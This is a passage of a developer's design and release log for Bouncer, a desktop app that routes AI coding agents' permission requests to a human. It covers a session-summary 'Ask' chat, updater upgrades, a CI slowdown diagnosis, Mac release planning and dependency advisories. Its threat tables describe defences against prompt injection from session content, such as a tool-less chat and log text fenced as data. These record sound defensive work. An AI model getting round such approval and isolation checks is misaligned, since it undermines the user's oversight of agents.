to `redact_out`, used only by Ask, and `redact` is back as on `main`; (4) a
failed send lost the log: it's spent only once sent, and the page keeps it
and the question; (5) a held log beat an attached file with a false chip:
a file's Ask drops it; (6) the page's copy outlived the hold: it lets go
then, saying so; (7) "New chat · no tools" showed before anything was sent
and stayed after ×: the new chat starts on Send. Also skipped:
`repeatsCompactSummary`, `isVisibleInTranscriptOnly`, tool-result records.

Left as they are: in stream-json mode `init` comes after the first message
is written, so a run that somehow had tools is stopped at `init` with the log
already at the process; `--tools ""` is the barrier before it (the pattern
every chat uses). A real run on macOS is unproven (Windows only). A linked
top-level `projects` or `sessions` folder is followed: it needs the user's
own write access. `\u{XXXX}` shows as a chip in the preview, the same text
underneath.

### Test instance (2026-10-30)

A scratch instance over CDP (page clicks only), the fake `claude`, a
hostile scratch transcript, 21 checks. What the fake received equalled the
preview plus the question (whitespace normalised); its argv had `--tools ""`
on the first message and the follow-up, and `Read,Grep,Glob` again on a
plain chat after ×. No secret, output or file body in the preview; `<img
onerror>` stayed text; Cursor showed the line, not a button; Codex showed
the vendor line. Two things only the real app showed: new commands must be
in `build.rs` and `capabilities/main.json` (the app refused them), and
every session event redraws the panel, which threw a reader back to the top
of the log (now kept, with keyboard focus).

### Threats

| Threat | Fix |
| --- | --- |
| Prompt injection from the session (web pages, files, tool output) | No tools (`--tools ""`, proved by a real run), any tool at `init` stops it, no prompts, no MCP; digest fenced as data; tool outputs left out; the answer is text only, never a decision |
| Secrets in the session | Tool outputs and file bodies never sent; every line through `redact`; the preview shows exactly what goes before Send and says redaction can miss things |
| The page swaps what is sent | The digest stays in the backend; the page sends a single-use ID |
| Sent without a click | Read only on Ask, sent only on Send |
| Sent somewhere else, billed elsewhere | Only the locked chat (confirmed native `claude.exe`, the user's login, scrubbed env, `apiKeySource` must be `none`) |
| A Codex session crossing vendors unnoticed | The preview names Anthropic on every Ask |
| An answer read as an audit | Fixed wording and "Partial log" line |
| A hook-supplied path reads another file | `transcript_path` never used; a known session's UUID in its agent's own folder; no links, owner checked |
| Writing to or resuming the real session | Opened read-only; never `--resume`; `--no-session-persistence` |
| A huge session | 8 MB tail, 1 MB line limit, 40 KB digest |
| Hostile text in the preview or answer | `textContent` only |
| Stored copies | Memory only, until sent or dropped |

### Done when

- [x] Ask on a Claude Code session: preview, Send, a streamed answer (fake `claude` on a test instance; the real hand check comes with the release)
- [x] Codex digest from scratch Codex 0.163.0 rollouts
- [x] Copilot / Cursor sessions have no Ask; Settings says which agents work
- [x] Tests: tool outputs and file bodies never in the digest; `isMeta` / sidechain / Codex wrappers left out; secrets redacted incl. `NAME = value`; 40 KB cap; unknown session, non-UUID, link and owner refusals; the no-tools argv is a constant that differs from `LOCKED` only in `--tools` and the system line, never `--resume`; any tool at `init` stops the no-tools run; a digest never joins a run with tools; single-use ID; nothing read before Ask; the answer can't reach a decision
- [x] CPU while an answer streams measured: 7.2% of a core (50 s, app + WebView2, fake `claude`), under the chat's 15%
- [x] TESTS and BRIEF updated; CI green on Windows and macOS; reviewer agent
- [x] Charan's OK on the safety design, his merge (#69, 2026-10-30)
- [x] Release v0.13.0 published, hand checks (2026-10-30)

**v0.13.0 published (Charan, 2026-10-30).** Manual checks (Charan, his own
desktop, the installed build; Claude Code 2.1.312): the update to 0.13.0
came through the updater (TESTS UP8); Settings shows 0.13.0 (U11), Claude
Code hooks Installed (I8) and the line that says which agents work (AS7).
On a short real session in a throwaway folder (a read of `note.txt`, a fake
`API_KEY` in the prompt): the preview said where it goes and had the
"Partial log" line, showed the key as `[redacted]` and the tool line as
"(output left out)", had no file body, and ended at "Their question:". The
log dropped and came back on a second Ask. A real answer (Default,
`claude-opus-5-5`) described the session from the log and refused to run
`whoami`: no tools, no chip (AS14). Roadmap f is done; Codex stays checked
on fake-model files only.

The hand steps said "New chat · no tools" would show; it shows only over a
chat that already has messages, so not in this check (TESTS AS11's test
covers it).

### Copilot and Cursor stay out (Charan, 2026-10-30)

Ask stays on Claude Code and Codex for now. A possible follow-up, not on
the roadmap: Copilot needs a new scratch install to audit its session
files; Cursor gives no transcript (`transcript_path` is `null`), so it
needs another source of the log, audited first. Either one comes back with
the same digest, redaction and preview rules.

## v0.13.1 — Updater plugin 2.14.0 (2026-10-30)

Dependabot #71 (`tauri-plugin-updater` =2.13.3 → =2.14.0, replacing #57)
and #72 (`@tauri-apps/cli` 2.12.4, `vite` 8.3.5) go out together: one is
the updater, the other builds the installer and signs it. Charan approved
the plan: v0.13.1, then a notes-only v0.13.2, because 0.13.0 → 0.13.1 is
still installed by plugin 2.13.3; only 0.13.1 → 0.13.2 runs 2.14.0.

**Platform key (Charan's condition).** Plugin 2.13.3 and 2.14.0 both search
`{os}-{arch}-{installer}`, then `{os}-{arch}`, so `windows-x86_64-nsis`,
then `windows-x86_64`. Ours is `windows-x86_64`, confirmed from the plugin's
source and the published v0.13.0 `latest.json`. A wrong key would be an
error from `check()`, which `update.rs` ignores, so no update would ever
show. Nothing checked this against the plugin, so
`scripts/check-updater-target.mjs` now does (TESTS UP9): the key in the
release job, before the draft; the plugin's own source in the tag's checks.

**Also read in 2.14.0:** `install()` now verifies the bytes too (harmless,
same bytes), and a signature's version is compared with `latest.json` when
it has one. Ours have none (`signer sign` without `--app-version`), so that
check passes. Adding `--app-version` would bind each signature to its
version; not done here.

**Review (2026-10-30, a reviewer that wrote none of this):** #71 and #72
clean: no new crates, no new config, `signer sign` unchanged, the NSIS
rename doesn't reach our hooks. Two low findings on #74, both fixed: the
step would first have run on Ubuntu at the tag and needed crates.io after
the build (450 crates, 3m42s cold), so the source check moved to the tag's
checks; this section and BRIEF were missing.

**v0.13.1 published (Charan, 2026-10-30).** Manual checks (Charan, his own
desktop, the installed build): the update 0.13.0 → 0.13.1 came through the
updater, still installed by plugin 2.13.3 (TESTS UP8); Settings shows
0.13.1 (U11); Claude Code hooks Installed (I8); a real session showed in
the island. Next: the notes-only v0.13.2, the first update installed by
plugin 2.14.0.

**v0.13.2 published (Charan, 2026-10-30).** Manual checks (Charan, his own
desktop, the installed build; Claude Code version not reported): a quick
start on 0.13.1, then the update 0.13.1 → 0.13.2, the first one installed by
plugin 2.14.0 (TESTS UP8); Settings shows 0.13.2 (U11); Claude Code hooks
Installed (I8); the risky card on reading `~/.claude/settings.json`, denied
(G4); Ask answered about that session (AS14).

**What built the published v0.13.2 files.** Run 41142016410, attempt 2. The
installer, its updater signature and its checksum came from the `build` job
on windows-2025-vs2026 **20261021.278.1**, the older image, and so did the
installer test that passed before it. `latest.json`, `SHA256SUMS.txt` and
the draft came from the `release` job on ubuntu-24.04 20261025.353.1.
Attempt 1's installer test ran on 20261030.294.1, failed, and built nothing.

### The installer test's pipe failure (2026-10-30): the runner image

**Cause: the first read of the WebView2 runtime on image 20261030.294.1.**
On that image the runtime's folder reads about seven times slower the first
time than on 20261021.278.1. Nothing in Bouncer changes that: the read test
has no Bouncer in it. Tauri builds the window before our `setup` runs and
wry waits there for WebView2, so the pipe opens only once WebView2 is up.
A slow runtime read leaves what the failed run showed: the app alive, no
pipe. Why those files read slowly isn't known. The image's notes don't say,
and the same-size `msedge.dll` in Edge's own folder reads at normal speed on
the same machine, so it's those files and not the disk as a whole.

The image can't be pinned on GitHub-hosted runners, so four throwaway runs
(branch `diag-installer-pipe`, deleted; runs 41153098538, 41153816043,
41154795559, 41155607454) ran jobs in parallel and took whichever image
each job landed on. First launch to pipe, in seconds:

| Case | Jobs | Time |
| --- | --- | --- |
| Old image, normal | 9 | 3.1 to 5.0 |
| New image, normal | 4 | 13.8, 23.5, 57.0, 63.7 |
| New image, dumps and snapshots on | 12 | 7.5 to 58.1, 5 over 30 s (dumps add delay) |
| New image, runtime read first | 5 | 1.5 to 2.4 |
| New image, data folder wiped, relaunch | 7 | 0.5 to 0.8 |

First read of the runtime folder (871 MB, no Bouncer): old image 133 to 184
MB/s (18 jobs), new image 16 to 30 MB/s (5 jobs); a second read about 5,000
MB/s. Edge's own `msedge.dll` on the new image: 231 to 527 MB/s.

What the machine was doing during a stall: `DIAG` marks in the app put all
the time before `setup` (13.5 s and 58 s, against 3.0 s on the old image);
from `setup` to the pipe takes about 50 ms. CPU 2 to 8%, disk 100 to 550%
busy, queue up to 10. The app's main thread waits in the message loop and
WebView2's browser thread waits too. No crash. Across every snapshot the
Application, System, Defender, AppLocker and CodeIntegrity logs have no
errors; the only warning is a routine DCOM 10016. WebView2's own log was
asked for but never written, so it adds nothing.

| | 20261021.278.1 | 20261030.294.1 |
| --- | --- | --- |
| WebView2 | 155.0.4283.62 | 156.0.4314.50 |
| Edge | 155.0.4283.62 | 156.0.4314.56 |
| OS build | 26100.33650 | 26100.33674 |
| Defender product | 4.18.26090.9 | 4.18.26100.4 |
| Defender engine | 1.1.26100.4 | 1.1.26100.4 |
| Defender signatures | 1.463.47.0 | 1.463.33.0 |
| Real-time protection | off | off |
| Exclusions | `C:\;D:\` | `C:\;D:\` |

Defender is ruled out as a scanner: real-time protection is off and both
drives are excluded on both images. WebView2 156 isn't slow in itself: with
the files read first it starts faster than 155 did, and Charan's desktop
runs the same 156.0.4314.50, where 0.13.2 started quickly (warm, not a first
run). Roughly half of the normal first launches on this image pass 30 s, so
the release workflow will stop on it often as the image rolls out.

Known behaviour this exposed: while WebView2 starts, the pipe isn't open, so
hooks find nobody and Claude Code asks in its own terminal (fail safe). On a
slow disk a first launch can make that window long.

**The test fix (Charan, 2026-10-30).** `installer-test.ps1` reads the WebView2
runtime folder before the first launch; its 30 s limit stays, so a stall in
Bouncer's own startup still fails it. The cold number moved to
`cold-start.yml`: its own workflow on tags, on PRs that touch startup and by
hand, with nothing warmed. It writes the seconds to the pipe in the run
summary, warns above 30 s and fails above 120 s. It's not a required check
and `release.yml` doesn't reference it, so neither a merge nor a release
waits for it. A release's installer test no longer proves a cold start:
read the Cold start run for that.

**Audit: could the pipe open before WebView2 is ready? (2026-10-30, no code.)**

Today, while WebView2 starts, the relay finds no pipe and exits at once, so:
Claude Code asks in its terminal, nothing waits, and the event is lost.
Session rows and the log miss it, rules don't auto-allow, and **Guard every
mode doesn't flag** a risky request in auto or bypass mode. That is the same
gap as Bouncer not running, and fail safe. It matters only for the length of
a first launch on a slow disk.

Possible: set the window to `"create": false`, keep the bind where it is in
`setup`, and build the window at the end of `setup` (the bind needs `Island`
managed first, and `tick` needs `Chats`). `show` already copes with no
window (`get_webview_window` returns `None`) and `subscribe` replays the
desk's view, so events taken early reach the page once it's up. Connections
are served by their own threads, and the desk doesn't need the main thread.
Bonus: a second launch quits before starting WebView2.

The trap is a request that waits for a card nobody can see. Claude Code's own
prompt is up alongside a card, so it isn't held. An agent whose hook runs
before its own prompt is: Copilot would sit up to 100 s (Codex looks the same,
not confirmed), against an answer at once today, and a broken WebView2 would
make every such request wait out that 100 s. That breaks "never block the
agent". So a request that needs a card before the page has
subscribed must get **nothing at once**, with the terminal prompt as today.
Rules and the guard need no page, so they'd work from the start.

Cost: about 30 lines plus tests (the desk's "page is up" flag, the window
moved into `setup`), and a full hand check. Risk: the window's creation order
is sensitive (the drop target only worked once the window was created
visible, roadmap d), and macOS shares the path. It changes what Bouncer
allows during startup, since rules begin earlier, so it's a safety design
for Charan.

**Decision (Charan, 2026-10-31): not now.** Do it only in the "nothing at
once" form, if `cold-start.yml`'s numbers or a user report show it's needed.

## Roadmap g — Mac release (current)

Audit, 2026-10-31. The Phase 9 checklist below is from 2026-10-03; this adds
what was built since. No code yet. Apple's first-run and signing behaviour
below comes from what's known of it, not a test here: step 3 proves it.

**Already right on macOS:** hook commands (`sh` quoting, Copilot's `bash`
field, `; exit 0`, Codex's `command`; `hooks.rs` picks per OS and tests both);
the socket, private folders and files (CI and the smoke test); `claude` found
outside a GUI app's short PATH, Mach-O accepted; `bundle.mjs` builds the host
target; the smoke test runs the debug app with a real relay and socket.

**Gaps found:**

| Gap | Where | Fix | Safety? |
| --- | --- | --- | --- |
| No Mac build in a release | `release.yml`, `version.mjs check` (NSIS only) | A `build-mac` job: `.app`, `.dmg`, checksums; universal, so the relay and CLI need both targets joined | |
| Updater can't reach a Mac | `latest-json.mjs` writes only `windows-x86_64`; `check-updater-target.mjs` requires it as the sole key | Add `darwin-aarch64` and `darwin-x86_64` (the `.app.tar.gz` and its signature); check all three against the pinned plugin | |
| No signature on the bundle | no `bundle.macOS` in `tauri.conf.json` | Ad-hoc identity (`-`), so the sidecars are sealed; a linker-only signature can read as "damaged" on Apple Silicon | |
| **Hooks written from a throwaway path** | `hooks::relay` uses the running program's folder. Started from the `.dmg`, or from Downloads (Gatekeeper's translocation), that path disappears | Refuse Install there and say "move Bouncer to Applications first" | **Yes:** changes what's written to an agent's settings |
| No uninstaller | Windows' NSIS step runs `uninstall-hooks`; Trash runs nothing, leaving hooks that point at nothing. Copilot and Cursor stay safe (`; exit 0`); Claude Code and Codex would show a hook error | README steps with the `bouncer uninstall-hooks` path; a Settings "Remove hooks" row if the Trash case proves noisy | Removal only with the diff and a yes |
| "Start with Windows" | `autostart.rs` is a stub on macOS | Nothing to do: `enabled` gives `None` there, so the row is already hidden (the audit was wrong; TESTS W2). A LaunchAgent is a later item | |
| Wording | "Ctrl+Alt+B" in Settings (it's Control+Option+B); other Windows names | Per-OS text; keep the same keys | |
| Unproven since Phase 9 was written | Ask's no-tools run; file drop with WKWebView; Explain and chat in a real login; question cards; CPU and memory on WKWebView; `set_focusable` toggling | Hand list (step 3) | |

**What CI can prove, no Mac needed (step 1):** the universal build; `codesign
--verify` and `hdiutil verify`; a Mac version of the installer test (mount,
copy to `/Applications`, launch, hooks into a scratch folder, a card through
the installed hook, Bouncer's own translocation refusal against a fake path);
`latest.json`'s keys; a screenshot of the released app. Clicks on a runner are
unlikely to work (macOS's Accessibility permission).

**What only a real Mac can prove (step 3):** the first-run prompt, the update
installing over itself, the look, keyboard focus, menu-bar placement, sounds,
real sessions for each agent, VoiceOver, a second user refused.

**Steps:** 1 the release job and checks in CI, no tag; 2 the code gaps above
(own PR, with TESTS and BRIEF); 3 a tag, a draft, and the hand list on a real
Mac; 4 the update to the next version on that Mac. Windows must stay as it is
at every step: `release.yml`'s Windows job, keys and `latest.json` entry
aren't weakened.

**Decisions (Charan, 2026-10-31):**
- **Real Mac:** a friend's Mac, for step 3 onwards. It needs Claude Code logged
  in and a second macOS user for one check. Steps must work for someone who
  has never seen Bouncer (rule 6b).
- **Signing:** unsigned, $0: an ad-hoc signature and Open Anyway, said plainly
  in the README with checksums and attestations. No Apple Developer account.
- **Hook path:** Install hooks is refused from a `.dmg` or a translocated
  path, nothing is written, and the row says to move Bouncer to Applications.
- **Mac build fails on a tag:** no draft at all. A release always has both
  platforms and `latest.json` is never half-filled. This applies from the
  first release with Mac in it; a Mac problem can hold up a Windows fix.

- **Escape hatch (added the same day):** a Mac job failing on a tag still
  means no draft. If a fix is urgent, Claude proposes a Windows-only release
  and waits for his OK; it never happens on its own.
- **First-open steps:** release notes and README give the exact steps for
  current macOS (System Settings → Privacy & Security → Open Anyway), tested
  on the friend's Mac, with the macOS version they were tested on. Until then
  they're untested text, so they can't ship.
- **Friend's Mac, one visit:** Charan signs into Claude Code with his own
  account and signs out after. The second macOS user only with the friend's
  OK, deleted at the end. He gets one complete checklist in advance (rule 6b):
  what to install, every check, cleanup, including Bouncer's hook entries and
  app data on that Mac. It's `docs/mac-checklist.md`.
- **The visit (Charan, 2026-11-02):** everything happens in a temporary macOS
  user, `bouncertest`, deleted at the end. No GitHub sign-in on the friend's
  Mac: the test build is a public pre-release, downloaded in Safari (a USB
  copy wouldn't be quarantined, so no Open Anyway prompt). Part H, the update,
  runs the same day and only if every step of A to G passed; if anything
  fails, publish nothing.
- **Pre-releases and the updater:** GitHub's REST docs define "latest" as the
  most recent non-prerelease, non-draft release; they don't say how
  `/releases/latest/download/` treats pre-releases, and that URL is the only
  guard (the plugin has no such notion). So the checklist checks it live right
  after the pre-release, with the way back to a draft beside it.
- **The patch needs a PR:** the "NOT TESTED YET" line comes from
  `release-notes.mjs`, so it must be replaced in a merged PR before the patch
  tag, or the patch's draft carries it again.

Decided here, not asked: universal (Apple Silicon and Intel), as Phase 9
says; the friend's Mac proves one architecture, so the release notes say which.

**Step 1 (the release job, no tag):**
- `bundle.mjs --universal` builds the relay and CLI for both targets, joins
  them with `lipo` (Tauri needs both slices and the joined file), builds with
  `--target universal-apple-darwin`, and makes
  `Bouncer_X_universal.app.tar.gz`. `createUpdaterArtifacts` stays off, as on
  Windows, so the key never reaches a build; the archive is ours. The plugin
  drops each entry's first folder, so it must hold one `Bouncer.app` and no
  `._` entries (`COPYFILE_DISABLE`).
- `signingIdentity: "-"` sits in `tauri.release.json`, not `tauri.conf.json`,
  because only that build has the sidecars.
- `check-mac-bundle.sh` runs in the installer test and again on the real
  build, before the key's step.
- Both darwin keys point at the one archive and signature.
- **The hatch:** `gh workflow run release.yml --ref vX.Y.Z -f windows_only=true`
  on the tag that made no draft. It has to skip the Mac rows of CI and the
  installer test too, or a Mac-only failure there would still stop it. A run
  by hand refuses a branch. Macs on such a release find no key: the update
  check ends quietly and they stay put; the notes say so.
- The notes carry a "NOT TESTED YET: don't publish" line where the first-open
  steps go. It stays until step 3 replaces it.
- No first-open text in the README yet, for the same reason.

**Found by the first CI run of the installed `.dmg`** (TESTS M7, M8). The test
passed while the screenshot showed no card and a Dock icon; it only proved the
relay waited. The window was the card's size at x -32065:
- macOS moves a window later (tao dispatches it), so a second layout soon after
  the first read the parked position, took it for a drag and anchored there.
  Later launches in the same run placed it, so it's a race, and the smoke
  test's debug timing hid it. On macOS only (Charan, 2026-10-31), a window
  still parked is no longer a drag; on Windows `parked` is always false. The
  same delay could still shift the anchor a little after a move while the
  card is resizing: watch for it in the drag check (Mac checks).
- The bundle had no `LSUIElement`, so it starts as a normal app before
  `ActivationPolicy::Accessory`. `crates/app/Info.plist` sets it.
- The test now needs a window of a card's height on a screen, which the page
  sets, so it can't pass on a waiting relay.

**Step 2 (the code gaps):**
- `hooks::relay_to_install` is the one way Settings and `install-hooks` get
  the relay, so both refuse, and the row shows the reason as its note. Macs
  only; removal is never refused.
- **Wider than decided, for Charan at the merge:** "from a `.dmg`" became
  anything under `/Volumes`, so an app on an external drive is refused too.
  Std alone can't tell a read-only image from a drive, and hooks on a drive
  also point at nothing once it's unplugged. It only refuses, nothing is
  written, and `--relay` stays as the way round.
- The installer test runs the refusal from the real open `.dmg`. A real
  translocated path needs quarantine and a Mac: unit test here, hand list there.
- Uninstall: the README's steps use Settings' existing Remove…; no new
  Settings row, per the audit, unless the Trash case proves noisy.
- Wording: only the shortcut's name needed changing.

**Flake, same day:** `a_symlinked_project_is_the_same_project` failed once on
macOS. `setup()` named its folder by the clock alone, macOS ticks in
microseconds, and a test ending deletes its folder, so two tests could share
one. Reasoned from the code, not reproduced. It failed safe (no allow).

**Threats:**

| Threat | Fix |
| --- | --- |
| A Mac build breaks a Windows release | Mac jobs separate; a failure means no draft (decided), and no half-filled `latest.json` |
| A hook path that later vanishes | Refusal above; `Moved` status already shows it |
| A Mac update signed with the wrong key or unchecked | Same updater key and step rules as Windows: only the pinned CLI, only that step |
| Ad-hoc signature read as trust | README says plainly it's unsigned, with checksums and attestations |

**Done when:** a tag produces a Mac `.dmg` beside the Windows installer;
`latest.json` serves both; Windows checks all still pass; the Phase 9 Mac
list and this audit's hand list pass on a real Mac (TESTS M3); the update
works there; README has Mac install, verify and uninstall steps.

### Weekly advisories and a new clippy lint (2026-11-23)

The weekly advisories run failed on two advisories, both reached only through
Tauri's crates:
- RUSTSEC-2026-0594: cookie 0.18.2's private-cookie nonces can repeat after a
  fork. Bouncer doesn't use private cookies and never forks.
- RUSTSEC-2026-0592: url 2.5.8's `Url::origin()` overflows the stack on deeply
  nested `blob:` URLs. Bouncer never calls `origin()`, and only our own page
  navigates.

Neither was reachable as Bouncer is used. Both are fixed with `cargo update -p
cookie -p url` (cookie 0.18.3, url 2.5.9, form_urlencoded 1.2.3): a lockfile
bump, no new crate.

Separately, Rust 1.100's clippy flags `needless_bool` in `drop::remote`. It
failed every PR's `check` job from 2026-11-13, Dependabot's included.
`remote` is rewritten with the same behaviour: the network-drive lookup is
still only made when the path isn't already a `\\` or `//` path.

### serde_json advisories and Dependabot's ignores (2026-12-09)

The weekly advisories run (2026-12-07) failed, and so did every PR's `deny`
job from 2026-12-04:
- RUSTSEC-2026-0649 (deserializing `RawValue` from a map skips validation)
  and RUSTSEC-2026-0650 (parsing a `Value` from untrusted input can overflow
  the stack), serde_json 1.0.154. Bouncer has no `RawValue`, but the relay
  and the app parse agent input into a `Value` (`relay/src/main.rs`; in core
  `ask.rs`, `ipc.rs`, `chat.rs`), so 0650 is reachable in principle (the
  default depth limit of 128 is on). In the relay, a stack overflow aborts
  it before anything is printed on stdout (a non-zero exit, not rule 1's
  clean exit 0), so it can't turn into an allow; in the app it would lose
  the card.
- pin-project-lite 0.2.17 was yanked.
- While this PR's first CI ran (2026-12-09), serde, serde_core and
  serde_derive 1.0.229 were yanked too.

Fixed with `cargo update -p serde_json -p pin-project-lite -p serde -p
serde_core -p serde_derive` (serde_json 1.0.157, pin-project-lite 0.2.19,
serde 1.0.230): a lockfile bump, no new crate. As before, `cssparser-macros` moved
from `syn` 3 back to `syn` 2 on the re-resolve; harmless.

Dependabot (Charan asked why it opens PRs "for no reason"): it checks every
week and opens a PR for anything newer. Two kinds can't help:
- **windows-sys majors** (#91, 0.61 → 0.101): the relay needs nothing new,
  and it would add a third windows-sys to the tree. Ignored; moved by hand
  when needed.
- **`@tauri-apps/api` minors without the `tauri` crate** (#92): Tauri's build
  refuses a different minor on each side, and Dependabot's npm and cargo
  runs are separate, so the PR can never pass. Both sides' minors are
  ignored and bumped by hand together (as #88 did); patches still come.
  Only `tauri` itself: the plugins version on their own, and the updater
  plugin's bumps must keep showing.

A frontend test pins the ignore list and refuses any `versions:` or
`allow:` key (TESTS W16), so nothing more is hidden by accident. Ignores also
stop Dependabot's security PRs for those bumps. An advisory in `tauri` or
windows-sys still fails the weekly advisories run and every PR's `deny` job;
one in `@tauri-apps/api` fails every PR's `npm-audit` job.

### Dependabot monthly (Charan, 2026-12-09)

Weekly version updates meant about three PRs a week, most of them small
bumps nobody needed that week. Security doesn't depend on them: the weekly
advisories run and every PR's `deny` and `npm-audit` jobs fail on an
advisory or a yanked crate (as serde_json and serde did). Cargo, npm and
GitHub Actions are now `interval: monthly`; the advisories run stays weekly.
Pinned in TESTS W16.

## Phase 8 — Music (~1 week)

Roadmap e: within the motion and CPU budget.

- **Audit:** Windows media controls (`GlobalSystemMediaTransportControlsSessionManager`
  via WinRT): what it needs (likely the `windows` crate, a new dependency to ask
  about), idle cost of listening; macOS later.
- **Implement (Windows):** now playing (title, artist, app) in the island;
  play/pause/skip for any player; the ball dances while music plays.
- **Test:** no player, several players, player closing mid-track; hostile track
  titles render inert.
- **Verify:** no network calls (no album-art fetching); idle CPU ~0%; feature can
  be turned off.

| Threat | Fix |
| --- | --- |
| Track metadata injects markup | `textContent`; hidden characters made visible |
| Listening costs CPU | Event-driven, no polling; off switch |
| New native dependency | Asked first; cargo deny; Windows-only target |

Phase 8 is done when:

- [ ] Now playing + play/pause/skip work with at least two players on Windows
- [ ] Ball dances while playing; reduced motion respected
- [ ] fmt, clippy, tests green locally and in CI

## Phase 9 — Packaging and release (~1 week)

Split by the roadmap: Windows release is c (with the hooks warning, pulled
forward), Mac release is g, Linux is i.

- **Audit:** document unsigned-app warnings per OS; Defender false-positive process;
  check eligibility for free SignPath Foundation signing.
- **Implement:** release workflow on `v*.*.*` tags: macOS universal `.dmg`, Windows
  NSIS `.exe` (per user; no MSI, roadmap c), SHA-256 checksums, GitHub build attestations; README with pitch, demo GIF,
  install / verify / uninstall steps, privacy statement.
- Settings warns when installed hooks are missing events; one click re-installs.
  (Same rules as `install-hooks`: shows the diff, asks, dated backup, atomic
  write; only our entries change.) Pulled forward into roadmap c (Windows).
- **Test:** install, use, uninstall on clean Windows (own PC) and macOS (friend's Mac,
  using the CI build); `settings.json` restored exactly. Narrator (and VoiceOver
  on the Mac) reads the card, the list and Settings in order with their names
  (`docs/TESTS.md` UI16, M3).
- **Verify:** only the release job can write; no secrets in logs; README alone is enough.
- Commits: `ci: release workflow with checksums and attestations` →
  `docs: install, verify and uninstall guide` → `chore: v1.0.0`

### macOS-only code from Phases 1–4 (2026-10-03)

There's no Mac for development; the friend's Mac is for the Phase 9 check only.
"CI" means a test on the `macos-latest` runner; "smoke" means the planned
`ci: macos smoke test` job (after Phase 4 merges: launch the debug app, feed
it a session and a request, take a screenshot, check modes).

| What | Where | Covered by |
| --- | --- | --- |
| Socket path `~/Library/Application Support/Bouncer/bouncer.sock` | `relay/src/unix.rs` | CI (path unit test); smoke (the real folder) |
| Server refuses a socket folder that isn't `0700` and ours | `core/src/ipc.rs` | CI (`refuses_a_folder_others_can_open`); smoke (real folder is `0700`) |
| `getpeereid` same-user check, both ends | `relay/src/unix.rs`, `core/src/ipc.rs` | CI for the same-user path (ipc and relay tests connect through it). **Another user refused: human** |
| Relay fail-safe over the socket (no app, slow app) | `relay/tests` | CI |
| Rules file / folder owner + mode check, links refused | `core/src/rules.rs` | CI (`files_others_can_write_are_refused`) |
| Rules file created `0600`, folder `0700` | `core/src/rules.rs` | CI |
| Log folder `0700`, day files `0600`, shared folder refused | `core/src/activity.rs` | CI (`files_are_private_and_shared_folders_refused`); smoke (real files) |
| `install-hooks` backup keeps the file's mode | `core/tests/install.rs` | CI |
| Symlinked paths (`/private/var` temp, links out of the project) | `core/src/check.rs`, `rules_cases.rs` | CI |
| Idle time from CoreGraphics (`CGEventSourceSecondsSinceLastEventType`) | `core/src/away.rs` | CI (call returns a value). **Real idle → away summary: human** |
| No Dock icon (`ActivationPolicy::Accessory`) | `app/src/main.rs` | **Human** |
| Menu-bar tray icon, greyed when paused, menu items | `app/src/main.rs` | **Human** |
| Transparent rounded window and shadow (`ROUNDED`); square fallback if it fails | `app/src/main.rs`, `styles.css` | Smoke (screenshot). **Look and corners: human** |
| Window never takes focus; first click works (`focusable: false`, `acceptFirstMouse`) | `tauri.conf.json` | **Human** |
| Placement under the menu bar, drag, multi-monitor, stays on screen | `app/src/main.rs` | **Human** |
| OS fonts (Segoe UI isn't on macOS; falls back to `system-ui`) | `styles.css` | Smoke (screenshot). **Human** |
| Real Claude Code on a Mac: hooks installed, Bash requests approved / denied from the island | all | **Human** |
| Unsigned app opens after "Open Anyway" | release | **Human** (Phase 9 itself) |

Mac checks for Phase 9 (a person on a real Mac):

- [ ] A second macOS user can't connect to the socket (getpeereid refusal)
- [ ] Idle 10+ minutes during a session, come back: the away summary opens
- [ ] No Dock icon; tray icon in the menu bar; Pause greys it and changes the tooltip; Wipe history and Quit work
- [ ] Island corners rounded with a shadow, nothing opaque around it; fonts look right
- [ ] The island never takes keyboard focus; one click on Allow / Deny works
- [ ] Tray "Open Bouncer" / "Settings…" give the island the keyboard (Tab, Esc); clicking elsewhere gives it back (5b `set_focusable` toggling)
- [ ] Sounds play without clicking the island first (WKWebView autoplay); idle CPU stays ~0 after a sound
- [ ] Island sits under the menu bar, can be dragged, comes back if dropped off screen, crosses monitors
- [ ] Real Claude Code session: hooks installed with `bouncer install-hooks`, a Bash request allowed and one denied from the island, an unanswered one falls back to the terminal
- [ ] Unsigned `.dmg` opens after "Open Anyway"; uninstall removes only our hook entries
- [ ] Bouncer in the Trash with hooks left in: Claude Code and Codex show a hook error and carry on asking (the README says so; only audited)
- [ ] A real translocated run (quarantined, opened from Downloads): Install hooks is refused

---

## Threat model

Core rule: every failure means "ask in the terminal," never "allow."

| Threat | Fix | Phase |
| --- | --- | --- |
| App fails open | Errors/timeouts return empty output; tests assert no default allow | 1 |
| App blocks the agent | Hard relay deadlines; exit 0 if app missing | 1 |
| Another user answers approvals | User-only socket/pipe + same-user check both ends | 1 |
| Oversized / malformed input | 1 MB cap, field trimming, parse failure → exit 0 | 1 |
| Settings file damaged | Backup, merge, diff, confirm, atomic write | 1 |
| Script injection in island | `textContent` only, strict CSP, minimal capabilities | 2 |
| Forged / replayed approval | Single-use random request IDs | 2 |
| Accidental approval | 600 ms arm delay, no default focus, Enter doesn't approve | 2 |
| Disguised dangerous command | Real parser, compound needs all parts allowed, unparsed → ask, hidden chars flagged | 3 |
| Path escape | Resolve fully; outside project → ask | 3 |
| Rules file tampering | Refuse files others can write; show changes | 3 |
| Secrets in history | Redact, no outputs, local, owner-only, retention, wipe | 4 |
| Supply chain | Few deps, lockfiles, cargo deny (+ weekly advisories), npm audit, Dependabot, SHA-pinned Actions | 0 |
| Chat run acts or is injected | Exec form, prompt on stdin, locked-down chat permissions | 6 |
| File sent by accident | Preview + confirm; limits; symlinks refused; contents never stored | 7 |
| Untrusted media / file / model text | `textContent`, hidden characters made visible | 5–8 |
| Tampered download | CI-only builds, checksums, attestations | 9 |

Out of scope: malware already running as the user (it can edit Claude Code's
settings directly). The README says so.

## Cost

$0. macOS: no Apple Developer Program ($99/yr) — users click "Open Anyway" once in
Privacy & Security. Windows: unsigned unless SignPath Foundation accepts the project —
users click "More info → Run anyway" once. CI, scanning and attestations are free for
public repos. No paid APIs.

## Decisions

- Name: **Bouncer**, bouncing-ball character.
- Repo and package name: **`bouncer-app`** (github.com/charanp11/bouncer-app).
  `bouncer` is taken on crates.io ("CLI sandboxing toolkit", 2026) and npm, and
  several small Claude Code permission-hook projects on GitHub already use it
  (karanb192/bouncer, karlkfi/claude-bouncer, clownware/bouncer). Crates are
  prefixed `bouncer-` (`bouncer-relay`, `bouncer-core`, `bouncer-app`); the app
  name stays Bouncer.
- Test machines: Charan's Windows PC; a friend's Mac (CI builds) for manual tests.
